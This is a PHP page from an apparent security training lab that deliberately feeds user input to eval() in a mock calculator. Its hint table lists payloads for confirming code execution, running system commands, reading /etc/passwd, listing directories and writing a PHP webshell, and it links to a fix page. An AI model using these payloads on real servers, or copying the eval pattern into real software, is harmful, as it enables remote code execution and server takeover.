<?php
/**
 * 代码执行 · Level 1：eval() 直接执行用户输入的 PHP 代码
 * 场景：一个「在线计算器」，用 eval 图省事
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$code   = (string) ($_POST['code'] ?? '');
$result = '';
$error  = '';

if ($code !== '') {
    // ================== 漏洞点 ==================
    // eval() 会把字符串当作 PHP 代码编译执行，
    // 用户提交的东西没有任何语法层面的限制 —— 可以写任意语句。
    // ============================================
    $evalCode = 'echo ' . $code . ';';

    ob_start();
    try {
        eval($evalCode);
        $result = (string) ob_get_clean();
        lab_log('RCE-EVAL', $evalCode, $result);
    } catch (Throwable $e) {
        ob_end_clean();
        $error = get_class($e) . ': ' . $e->getMessage() . ' —— payload 无效时 eval 会抛异常，失败不算执行成功';
        lab_log('RCE-EVAL', $evalCode, $error);
    }
}

lab_header('代码执行 · Level 1：eval()', '场景：在线计算器直接把用户输入交给 eval()');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$code = $_POST['code'];
eval('echo ' . $code . ';');   // ← 任意 PHP 代码都会被执行</pre>
  <p class="meta">正常用法是输入 <code>1+1</code> 得到 2；但只要闭合语句，就能执行任意函数。</p>
</section>

<section class="card">
  <h2>功能入口</h2>
  <form method="post" class="form">
    <label for="code">请输入算式（会被放到 echo 后面执行）</label>
    <textarea id="code" name="code" placeholder="1+1"><?= h($code) ?></textarea>
    <div class="row" style="margin-top:10px">
      <button type="submit">计算</button>
    </div>
  </form>
</section>

<?php if ($result !== ''): ?>
<section class="card">
  <h2>计算结果</h2>
  <pre class="out"><?= h($result) ?></pre>
  <p class="meta">实际执行的代码：<code><?= h($evalCode) ?></code></p>
</section>
<?php endif; ?>

<?php if ($error !== ''): ?>
<section class="card">
  <h2>执行异常</h2>
  <p class="err"><?= h($error) ?></p>
</section>
<?php endif; ?>

<?php
lab_hint(<<<'HTML'
<p>思路：先用 <code>;</code> 结束 echo 语句，再写自己的代码。依次尝试：</p>
<table class="tbl">
  <tr><th style="width:110px">目标</th><th>payload</th><th>说明</th></tr>
  <tr><td>验证执行</td><td><code>1;phpinfo()</code></td><td>看到 phpinfo 页面即确认代码执行</td></tr>
  <tr><td>命令执行</td><td><code>1;system('whoami')</code></td><td>代码执行 → 命令执行，一步到 RCE</td></tr>
  <tr><td>读文件</td><td><code>1;echo file_get_contents('/etc/passwd')</code></td><td>Windows 换成 <code>C:/Windows/win.ini</code></td></tr>
  <tr><td>目录列举</td><td><code>1;print_r(scandir('.'))</code></td><td>快速摸清站点结构</td></tr>
  <tr><td>写 webshell</td><td><code>1;file_put_contents('shell.php','&lt;?php eval($_POST[1]);?&gt;')</code></td><td>写到可访问目录后直接连蚁剑 / 冰蝎</td></tr>
</table>
<p>常见变形：<code>eval('echo '.$code.';')</code> 只多了个 echo，闭合方式仍然是 <code>;</code>。
若目标代码写成 <code>eval($code)</code>，则 payload 形如 <code>system('whoami');</code>。</p>
HTML);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    <code>eval</code> 是 PHP 语言构造而非函数，无法被 <code>disable_functions</code> 禁用，只能靠代码层面不用它。
    需要「算数」就用白名单结构化解析，见 <a href="/fix/code-eval.php">修复对照 · 代码执行</a>。
  </p>
</section>

<?php lab_footer(); ?>
